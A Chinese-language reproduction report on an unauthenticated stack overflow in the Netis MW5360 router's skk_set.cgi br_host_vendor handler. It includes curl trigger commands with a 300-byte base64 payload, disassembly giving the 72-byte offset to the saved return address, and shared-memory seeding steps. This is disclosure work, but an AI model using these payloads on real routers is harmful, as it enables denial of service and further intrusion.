# VULN-mw5360-47-stkof-br-host-vendor —— Netis MW5360 V1.0.1.7563 skk_set.cgi br_host_vendor_set/vendor Base64decode 栈缓冲区溢出（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Netis Systems MW5360 4G LTE Router，固件 V1.0.1.7563（镜像 digest：
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`）
- 漏洞组件：`/bin/netis.cgi`（MIPS32-LE，boa 对 `/cgi-bin/*.cgi` 一律 exec 它）→
  `/cgi-bin/skk_set.cgi` → `skk_set` 0x419790 → `loop_set` 0x4193b4 →
  `CGI_SET_FUNC_MAP`（0x43b2a0，20 字节表项）第 66 项 `br_host_vendor_set`
  （表项 0x43b7c8：name 0x428308 → 字符串 `br_host_vendor_set`，f1 0x418f94）
  → **`set_br_host_vendor` 0x418f94**
- 类型：**CWE-121 栈缓冲区溢出（未认证可达，需 host 列表里存在对应 MAC 的条目）**——
  `set_br_host_vendor` 的栈帧 0x78：`sw $ra, 0x74($sp)`、`sw $fp, 0x70($sp)`；
  在 0x41904c 对 form 里 `vendor` 字段调用 `Base64decode`，**目的地在 `$fp+0x2c`、
  无任何长度检查**；保存的 `$fp` 在 `$fp+0x70`、保存的 `$ra` 在 `$fp+0x74`，
  距缓冲区起点 `$fp+0x2c` 只有 **0x48 = 72 字节**。
- 触发：未认证 `POST /cgi-bin/skk_set.cgi`，表单
  `mode_name=skk_set&br_host_vendor_set=1&mac=02:11:22:33:44:55&vendor=<base64('B'*300)>`
  （`br_host_vendor_set` 是让 `loop_set` 分派到该表项的键名；`mac` 必须命中 host 列表里
  已有的一条；`vendor` 400 个 base64 字符 → 解码 300 字节，写穿 72 字节槽位）
- 与同固件其他条目的区别：
  - **不是 VULN-mw5360-07**（`QuickAfter` 0x416b34 的 ssid2g Base64decode，0x416c18）、
    **不是 VULN-mw5360-08 / CVE-2026-76070**（`login` 0x421858 的 password
    Base64decode，0x421928）、**不是 VULN-mw5360-09**（`rep_check` 0x4188f0 的 ssid，
    0x418dd0）、**不是 VULN-mw5360-22**（`portfw_check` 0x418400 的 comment，
    0x4185d4）—— 那四条是同类的 Base64decode 无界栈写，但落在不同函数、
    不同表单字段、不同调用点；
  - **不是 VULN-mw5360-41 / 42 / 23**（`loop_setTbl` 的 type 16 / type 2 分支）、
    **不是 CVE-2026-152159**（type 6 分支）、**不是 CVE-2026-76071**（type 12 分支）、
    **不是 VULN-mw5360-38**（type 11 分支）、**不是 VULN-mw5360-46**（type 10 分支
    strchr 未判空）；
  - 本条崩在 **`set_br_host_vendor` 0x41904c 的 `Base64decode`（PLT 0x42a370）**，
    入口是 `skk_set` 的 `br_host_vendor_set` 表项（`CGI_SET_FUNC_MAP` 第 66 项），
    与上面所有条目都不同。
- 可观察现象（对照 → 触发）：
  - 基线：`/var/log/boa.log` 无 segv_handler 行；`skk_get.cgi?...routerState` 返回
    `"login_flag":"0"`（未登录）
  - 前提对照（host 列表为空时）：`br_host_vendor_set=1&mac=02:11:22:33:44:55&vendor=b2s=`
    → HTTP 200 `["1"]`（`find_nHost` 找不到 MAC，handler 直接 return 1）
  - 本 lab 的 seeding 之后（见 §2）：`skk_get.cgi?...app=arpList` 的 JSON 里出现
    `"arp_mac":"02:11:22:33:44:55"`（host 列表里有该条了）
  - 对照：`vendor=base64("ok")`（解码 3 字节，在 72 字节槽内）→ HTTP 200 `["SUCCESS"]`，
    boa.log 无 segv_handler 行
  - 触发：`vendor=base64('B'*300)`（解码 300 字节）→ HTTP 200 且 **body 为空**
    （CGI 在返回、打印状态字之前就崩死），`/var/log/boa.log` 新增
    `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（segv 计数 0 → 1）
  - 崩后：下一条 `skk_set.cgi` 请求 → `["LOCK"]`（`/var/tmp/lock_all.lock` 残留）
  - 仍活：`GET /login.html` → 200（boa 本身没死，只死 CGI 子进程）
- 证据（本目录）：
  - `evidence/VULN-mw5360-47-stkof-br-host-vendor.pcap` —— **110 帧**真实抓包，
    56004 字节，sha256
    `7ccedc59fb49802e375226b0a47a63c6b0e1c82c9f27a7f964ba5378f791ee85`
  - `poc/vuln-mw5360-47-stkof-br-host-vendor.py` —— 可独立运行的 PoC，末行
    `REPRO_VERDICT: PASS ...`
  - 本报告
  - 本次运行 nonce：`RV-a31fefa9e9088488fc3ab524`（PCAP 原始字节里出现 **6** 次 =
    pcap 内 6 个 HTTP 请求的 `X-Repro-Nonce` 头）

CVSS 3.1（按实测：未认证可触发、单请求稳定崩掉 CGI 子进程）：
`AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` = **7.5（High）**
（说明：只计「稳定崩溃」的 A:H；同一溢出把保存的 `$ra` 覆盖为 0x42424242，未进一步验证
代码执行，故不按 C/I 计分也不声称 RCE，见 §7。AC:L 按「host 列表有至少一个客户端」是
局域网常态评估；若评审把该前置条件算作 AC:H，则公式上 5.9，低于 High 门槛——分歧点
写在这里，不隐藏前置条件。）

## 2. 前置条件与边界

- **不需要任何 Cookie**：`/cgi-bin/skk_set.cgi` 在出厂默认 MIB 态被 `IGD_GetCgiHandler`
  0x407900 的旁路放行（`skk_get.cgi` 返回 `"login_flag":"0"`，PoC 请求前先确认）。
- **必须满足的前置条件：`find_nHost(mac, host_list)` 非零**，即 br_host host 列表里
  有一条记录的 MAC 等于表单 `mac`。host 列表的布局（libapmib `__find_nHost` 0x2210c）：
  count 在 list+0xb0，记录在 list+0xb4 起、每条 0x60 字节，MAC 6 字节在 record+4
  （`memcmp(mac, record+4, 6)`）。指针在 netis.cgi 的全局 0x43d5d4，指向 SysV 共享内存
  （`/SYSV00004fd9`；netis.cgi 进程里 shmat 到 0x2b500000，boa 进程里 0x2b700000）。
- 真机上该列表由 libapmib `update_br_hosts` 0x2236c 读取
  `/sys/module/br_host/parameters/show_host` 填充（br_host 内核模块）；**本 qemu lab 里
  没有这个内核模块**（`/sys/module/br_host` 不存在且 `/sys` 只读），所以出厂容器里
  host 列表是空的，`arpList` 为 `[]`，此时 `br_host_vendor_set` 的 POST 只回 `["1"]`。
- **本 PoC 的 lab seeding（仅 lab 适配，不是漏洞步骤）**：PoC 在触发前用
  `docker exec` + `/proc/<boa-pid>/mem` 往共享内存列表里写一条 host 记录
  （count=1 @ +0xb0；MAC 02:11:22:33:44:55 写 +0xb8），把真机上「host 列表已有客户端」
  这个前置条件在 lab 里造出来。做法：找到 `/qemu-mipsel-static /bin/boa` 的 pid，从
  `/proc/<pid>/maps` 取那条 0x4000 大小的 `SYSV` 映射基址，用 busybox dd 写 16 字节。
  PoC 随后用 `skk_get.cgi?...app=arpList` 的 JSON 里出现
  `"arp_mac":"02:11:22:33:44:55"` 来确认 seeding 生效。
- 触发所需三个字段：`br_host_vendor_set=1`（让 loop_set 分派到该表项）、
  `mac=02:11:22:33:44:55`（命中 host 列表）、`vendor`（base64，长值）。
- 判定不靠 HTTP 状态码：对照与触发都是 HTTP 200；区别是 **body 是否为空**、
  boa.log 是否新增 segv_handler 行。
- 边界：只在本 Docker lab（qemu-mipsel-static 11.1.2）上验证，未测真实设备；
  未逐个测「show_host 在真机上的内容/何时有条目」（只按 qemu lab 的 shm 注入模拟）；
  `br_host_vendor_set` 表项是 `CGI_SET_FUNC_MAP` 第 66 项，未逐项复测其它 handler。

## 3. 复现环境

- 镜像：tag `:1.0.1.7563`（`docker images` 自发现），digest
  `sha256:5c7166bbbf3e0e7c88cf9bd294a8323d1c5148f0be3089709d6fc4891f413ebc`
- 固件：厂商 `MW5360_V1.0.1.7563.bin` sha256
  `2dd2ebf0a577d1d196d2768bbb4f9a2ba6a52bacb23cef6e5729421996c2025f`
  （rootfs 原样入镜像，未改动）；`/bin/netis.cgi` MIPS32-LE/uClibc，
  qemu-mipsel-static 11.1.2
- 容器：`docker run -itdP --name mw5360_sweep2_8`（只发布 80/tcp；
  本轮 `0.0.0.0:56600->80/tcp`，由 `docker port` 现查）
- 观测：`docker exec mw5360_sweep2_8 /hostbin/busybox sh -c 'cat /var/log/boa.log'`
  （镜像只发布 80/tcp；PoC 用 `docker ps` 按端口反查容器名；seeding 用
  `docker exec` + `/proc/<pid>/mem`）
- 抓包：宿主机 `lo0`，filter `tcp port 56600`；PoC 走 127.0.0.1 且禁用 HTTP 代理

## 4. 复现步骤（可重跑）

```bash
KIT=/Users/xuan/SEC/yixuan_skills/vul/kit
# 0) 本机 macOS 的垫片（kit 需要 GNU timeout）
export PATH=/Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563_build/work/bin:$PATH

# 1) 起一个全新容器（基线要求：boa.log 里没有 segv）
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep -E 'netis-mw5360:1\.0\.1\.7563$' | head -1)
docker run -itdP --name mw5360_sweep2_8 "$IMG"
PORT=$(docker port mw5360_sweep2_8 80/tcp | sed 's/.*://')
# 等 GET /login.html 返回 200

# 2) 一体化抓包 + 严格验证（本次 pcap 就是这样抓到的；--update-manifest 同时回写 MANIFEST）
cd /Users/xuan/SEC/chat/netis_mw5360_1.0.1.7563
bash $KIT/scripts/repro-verify.sh poc/vuln-mw5360-47-stkof-br-host-vendor.py \
    --target http://127.0.0.1:$PORT --cve VULN-mw5360-47-stkof-br-host-vendor \
    --iface lo0 --capture-port $PORT --max-secs 60 --update-manifest
# 末行应为 REPRO_VERIFY: PASS
```

手工最小复现（curl；先做 seeding，见 §2）：

```bash
# 未登录态
curl -sS --noproxy '*' "http://127.0.0.1:$PORT/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState" | head -c 120
# 前提对照（未 seeding）：-> ["1"]
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary 'mode_name=skk_set&br_host_vendor_set=1&mac=02%3A11%3A22%3A33%3A44%3A55&vendor=b2s%3D'
# seeding：往 boa 映射的 /SYSV00004fd9 共享内存里写一条 host 记录（PoC 自动做）
#   找 pid：/qemu-mipsel-static /bin/boa；取 /proc/$pid/maps 里 0x4000 的 SYSV 映射基址 BASE
#   printf '\001\000\000\000' | dd of=/proc/$pid/mem bs=1 seek=$((BASE+0xb0)) conv=notrunc
#   printf '\002\021\042\063\104\125' | dd of=/proc/$pid/mem bs=1 seek=$((BASE+0xb8)) conv=notrunc
#   -> skk_get app=arpList 的 JSON 出现 "arp_mac":"02:11:22:33:44:55"
# 对照（seeding 后）：-> ["SUCCESS"]
curl -sS --noproxy '*' -X POST "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary 'mode_name=skk_set&br_host_vendor_set=1&mac=02%3A11%3A22%3A33%3A44%3A55&vendor=b2s%3D'
# 触发（vendor = base64('B'*300)，400 个 b64 字符）：HTTP 200 空 body
V=$(python3 -c "import base64;print(base64.b64encode(b'B'*300).decode())")
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' -X POST \
  "http://127.0.0.1:$PORT/cgi-bin/skk_set.cgi" \
  --data-binary "mode_name=skk_set&br_host_vendor_set=1&mac=02%3A11%3A22%3A33%3A44%3A55&vendor=$V"
docker exec mw5360_sweep2_8 /hostbin/busybox sh -c 'tail -2 /var/log/boa.log'
#   -> ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-mw5360-47-stkof-br-host-vendor.pcap`；帧数 **110**；56004 字节；
  sha256 `7ccedc59fb49802e375226b0a47a63c6b0e1c82c9f27a7f964ba5378f791ee85`
- nonce：`RV-a31fefa9e9088488fc3ab524`（`MANIFEST.json` 的 `nonce`；PCAP 原始字节出现
  **6** 次 = pcap 内 6 个 HTTP 请求的 `X-Repro-Nonce` 头，证明抓包来自这次运行）
- 抓包元数据：`evidence/MAP.tsv`（file / sha256 / 110 / lo0 / `tcp port 56600`）
- 逐流摘要（`tshark -r ... -d tcp.port==56600,http -Y http`）：

| frame | 流 | 内容 |
|---|---|---|
| 5 / 25 | 0 | `GET /cgi-bin/skk_get.cgi?...routerState` → 200（未登录 `login_flag=0`） |
| 35 / 39 | 1 | `POST /cgi-bin/skk_set.cgi`（前提对照，未 seeding：`vendor=b2s=`）→ 200 `["1"]` |
| 47 / 67 | 2 | `GET ...app=arpList`（seeding 后）→ 200，JSON 含 `"arp_mac":"02:11:22:33:44:55"` |
| 76 / 81 | 3 | `POST /cgi-bin/skk_set.cgi`（对照，seeding 后 `vendor=b2s=`）→ 200 `["SUCCESS"]` |
| 90 / 94 | 4 | `POST /cgi-bin/skk_set.cgi`（**触发**，`vendor=base64('B'*300)`）→ 200，body **为空** |
| 103 / 105 | 5 | `GET /login.html` → 200（boa 仍活） |

- 抓包窗口在 frame 110（对 frame 105 响应的 ACK）处结束：PoC 在触发后只再发
  `GET /login.html`（已在 pcap 内）；「崩后 skk_set → `["LOCK"]`」是收尾后在同一个
  validation 容器上手工复核的（§5.2），不在 pcap 内。验证器判 PASS 所需的 nonce 绑定
  （6 次）与触发请求（frame 90）都在 pcap 内。
- 触发请求的 body（frame 90 的 `http.file_data`，逐字节核对）：478 字节，
  `mode_name=skk_set&br_host_vendor_set=1&mac=02%3A11%3A22%3A33%3A44%3A55&vendor=`
  后接 400 个 base64 字符（`QkJC` 重复），base64 解码 = **300 字节，全为 0x42 ('B')**。
- 关键控制字段（frame 35/76 的 body 同样含 `br_host_vendor_set=1` 与
  `vendor=b2s%3D`，即 base64("ok")）。
- 触发响应（frame 94）`http.file_data` 为空、`tcp.len 0` —— 对照 frame 81 的响应是
  `5b2253554343455353225d` = `["SUCCESS"]`，frame 39 的响应是 `5b2231225d` = `["1"]`。

### 5.2 关键响应 / 日志

PoC 在验证运行中的输出（`repro-verify.sh --capture-port` 的运行，同一 PoC、同一 nonce）：

```
[PASS] baseline: boa.log has no segv_handler line: segv_count=0
[PASS] unauthenticated context: skk_get routerState login_flag=0 (no cookie sent): HTTP 200 login_flag=0
[PASS] precondition: unseeded host list -> br_host_vendor_set POST returns ["1"] (find_nHost failed), no SUCCESS: HTTP 200 body='["1"]'
boa pid=26 shm_base=0x2b700000 map=2b700000-2b704000 rw-s 00000000 00:01 4                                  /SYSV00004fd9 (deleted)
[PASS] lab seeding: one host record (MAC 02:11:22:33:44:55) written into the br_host shm list: shm@0x2b700000 readback=01 00 00 00 00 00 00 00 02 11 22 33 44 55 00 00
[PASS] seeded host is listed by skk_get app=arpList (arp_mac=02:11:22:33:44:55): HTTP 200 arp_mac_present=True
[PASS] seeding + arpList leave boa.log without segv_handler: segv_count 0->0
[PASS] control: vendor=base64('ok') (3 decoded bytes, inside the 72-byte slot) -> ["SUCCESS"]: HTTP 200 body='["SUCCESS"]'
[PASS] control: short vendor adds no segv_handler to boa.log: segv_count 0->0
[PASS] trigger: vendor = base64('B'*300) (300 decoded bytes) -> HTTP 200 with an EMPTY body (CGI dies mid-request): HTTP 200 body=''
[PASS] trigger: boa.log records skk_set.cgi segv_handler (SIGSEGV): segv_count 0->1 tail=mv: can't rename 'cfg/netis_host.tmp': No such file or directory | ./skk_set.cgi(segv_handler+0x40)[0x4071d0]
[PASS] boa still serving /login.html (only the CGI dies): HTTP 200
REPRO_VERDICT: PASS ...
```

崩溃后容器内确认：`/var/log/boa.log` 末尾为
`./skk_set.cgi(segv_handler+0x40)[0x4071d0]`，`/var/tmp/lock_all.lock` 被留下，
再发一次 `skk_set` 请求 → `["LOCK"]`；`GET /login.html` 仍 200。

### 5.3 静态依据（`/bin/netis.cgi.mips`，基址 0x400000）

- `skk_set` 0x419790 → `loop_set` 0x4193b4 遍历 `CGI_SET_FUNC_MAP` 0x43b2a0
  （20 字节表项）。第 66 项（`(0x43b7c8 - 0x43b2a0)/20 = 66`）：
  name 0x428308 → 字符串 `br_host_vendor_set`，f1 = **0x418f94 `set_br_host_vendor`**
  （其余字段为 0）。`loop_set` 先 `get_form_value(params, entry->name)` 非空 → 调
  f1(params)（0x4194ec `jalr $t9`）→ 返回值 0 才继续到 `setTblList`（0x419594）。
- `set_br_host_vendor` 0x418f94（帧 0x78：`sw $ra, 0x74($sp)`、`sw $fp, 0x70($sp)`）：

```
00418f94  addiu $sp, $sp, -0x78
00418f98  sw    $ra, 0x74($sp)
00418f9c  sw    $fp, 0x70($sp)
00418fa0  move  $fp, $sp
00418fac..00418fb8  get_form_value(params, "mac")     -> 0x18($fp)   (字符串 0x427f34)
00418fc4..00418fd0  get_form_value(params, "vendor")  -> 0x1c($fp)   (字符串 0x427f38)
00418fdc..00418ff0  if mac == NULL -> return 1
00418ff4..00419000  str2mac(mac, $fp+0x24)
00419008..0041901c  find_nHost($fp+0x24, *(u32*)0x43d5d4)            (PLT 0x429e70)
0041902c..0041903c  if result == NULL -> return 1
00419040  addiu t8, $fp, 0x2c
00419044  move  a0, t8
00419048  lw    a1, 0x1c($fp)      ; vendor 表单值
0041904c  jal   Base64decode       ; PLT 0x42a370 —— 无长度检查
00419054..00419074  snprintf(host+0x34, 0x20, "%s" @0x4276ac, $fp+0x2c)
0041907c..0041908c  host+0x5c |= 1
00419090..004190a0  br_host_cmd(*(u32*)0x43d5d4, 0)
004190b0..004190c0  lw $ra, 0x74($sp); lw $fp, 0x70($sp); addiu $sp,0x78; jr $ra
```

- 溢出量：`Base64decode` 的目的地 `$fp+0x2c`，到保存的 `$fp`（0x70）是 **0x44 = 68**
  字节，到保存的 `$ra`（0x74）是 **0x48 = 72** 字节；触发值解码 300 字节，覆盖
  `$ra`（0x42424242）并继续写穿调用者栈帧，函数返回时 `jr $ra` 跳入 0x42424242 →
  SIGSEGV（二进制自带 segv_handler 0x407190 记 `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`）。
- 前置条件的实现（libapmib.so）：
  - `find_nHost`（PLT 0x429e70）→ `__find_nHost` 0x2210c：list+0xb0 是 count，
    list+0xb4 起、每条 0x60 字节，`memcmp(mac, record+4, 6)` 命中即返回 record 指针；
  - host 列表指针在 netis.cgi 的全局 0x43d5d4（本 lab 运行时 = 共享内存段
    `/SYSV00004fd9` 的 shmat 地址：netis.cgi 进程 0x2b500000、boa 进程 0x2b700000）；
  - `update_br_hosts` 0x2236c：`fopen("/sys/module/br_host/parameters/show_host","r")`
    （字符串经 GOT 槽解析）→ fseek(8) → fread(buf, 0x34, 0x80, f) 填 host 列表；
    本 lab 无该内核模块/文件 → 列表 count 仍 0。
- 关于「全表扫描」的结论（本轮系统排查）：libapmib 的 0x44 字节 MIB 描述符表与
  `loop_setTbl` 的 type 分支扫描见 `REPORT-VULN-mw5360-46-nullderef-settbl-ipv6.md`
  §5.4；本轮对 netis.cgi 里 `Base64decode`（PLT 0x42a370）的 8 个调用点逐一核了
  调用上下文：0x41602c（loop_setTbl type16 → VULN-41/23）、0x416c18（QuickAfter
  ssid2g → VULN-07）、0x4185d4（portfw_check comment → VULN-22）、0x418dd0
  （rep_check ssid → VULN-09）、0x41904c（**本条 set_br_host_vendor vendor →
  VULN-47**）、0x41c7d4（LteSMSText_Send：入口 LteSendMessage 先调
  lte_putAtCmdQueue，本 lab 阻塞挂死，未到达 decode）、0x41cfe0（LteSendMsg：dest
  0xa000 缓冲、POST 上限 0x2800，无溢出 → VULN-31 走的是同函数的 sscanf）、
  0x421928（login password → VULN-08 / CVE-2026-76070）。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 基线 | 无请求 | boa.log 无 segv | segv_count=0 |
| 未登录态 | `GET skk_get.cgi?...routerState` | `login_flag=0` | `login_flag=0` |
| 前提对照（未 seeding） | POST `br_host_vendor_set=1&mac=...&vendor=b2s=` | `["1"]`（find_nHost 失败） | 200 `["1"]` |
| lab seeding | 往 shm 写 count=1 + MAC 记录 | arpList 出现该 MAC | `arp_mac=02:11:22:33:44:55` |
| 对照（seeding 后） | vendor=base64("ok") | 200 `["SUCCESS"]`、无崩溃 | 200 `["SUCCESS"]`、segv_count 仍 0 |
| 触发 | vendor=base64('B'*300) | CGI 崩掉：空 body | 200、空 body |
| 触发证据 | 读 `/var/log/boa.log` | 出现 skk_set 的 segv_handler 行 | `./skk_set.cgi(segv_handler+0x40)[0x4071d0]`（0→1） |
| 崩溃后状态 | 再发一次普通 skk_set | `["LOCK"]`（锁文件残留） | `["LOCK"]` |
| 服务存活 | `GET /login.html` | 200 | 200 |

判定：同时满足「前提对照 `["1"]` + seeding 后对照 `["SUCCESS"]` 不崩 + 触发稳定
SIGSEGV（日志有 segv_handler 行、空 body）+ 触发请求体里 vendor 确实解码为 300 字节」
→ PASS（`repro-verify.sh` 严格判读，PCAP 含本次 nonce）。

## 7. 没测 / 未成功的部分（如实边界）

- **未验证控制流/代码执行**：只确认到 bad `$ra`（0x42424242）→ SIGSEGV；300 字节
  线性覆盖确实能碰到 saved `$ra`，但未构造出可控跳转（无 ROP/无栈地址泄露），
  故 CVSS 只按 A:H 计 7.5，不声称 RCE。
- **前置条件在真机上的表现未验证**：`/sys/module/br_host/parameters/show_host` 的
  内容格式（0x34 字节记录）来自 `update_br_hosts` 0x2236c 的 fread 步长推断，未在真机
  确认；host 列表何时有条目（是否含任意 LAN 客户端）未在真机验证。本 lab 是注入
  共享内存模拟该条件（§2）。
- **未找 HTTP 途径增加 host 列表条目**：netis.cgi 只 import `update_br_hosts` /
  `br_host_cmd` / `find_nHost`，无添加条目的 CGI 入口；lab 里只能靠 seeding。
- **CVSS AC 的分歧**：按局域网常态（有任一客户端在 host 列表）记 AC:L → 7.5；若把
  「必须有一次先决的 host 列表条目」算 AC:H，则公式上 5.9。如实列出，不隐藏。
- **同 handler 其他字段/其他 `CGI_SET_FUNC_MAP` handler 未逐个测**：`br_host_deny_set`
  （0x4190c8，用 `atoi(vendor)` 写 host+0x58）是相邻表项，未证明可溢出（未出 PoC）。
- **未测真实设备**、**未测认证态**：只在本 Docker lab（qemu-mipsel-static 11.1.2）
  的出厂默认 MIB、无 Cookie 请求上验证。

## 8. 参考

- 静态工具：`agents/main_lead/dis2.py` 与 `netis.cgi.dis`；libapmib.so 的符号表
  （`__find_nHost` 0x2210c、`find_nHost` 0x221a4、`update_br_hosts` 0x2236c、
  `Base64decode` 0x193fc）。
- 同固件其他交付：`REPORT-VULN-mw5360-07-stkof-quickset-ssid2g.md`（QuickAfter
  Base64decode）、`REPORT-VULN-mw5360-08-stkof-login-password.md` /
  `REPORT-CVE-2026-76070.md`（login password）、`REPORT-VULN-mw5360-09-stkof-wlbase-ssid.md`
  （rep_check ssid）、`REPORT-VULN-mw5360-22-stkof-portfwcheck-comment.md`
  （portfw_check comment）、`REPORT-VULN-mw5360-46-nullderef-settbl-ipv6.md`（同里的
  全表扫描总结与 type 10 空指针）。
- `REPORT-VULN-mw5360-46-nullderef-settbl-ipv6.md` §5.4（libapmib 描述符表 / 类型
  跳表扫描）；本轮该表的结论仍然成立，未新增该表的条目。
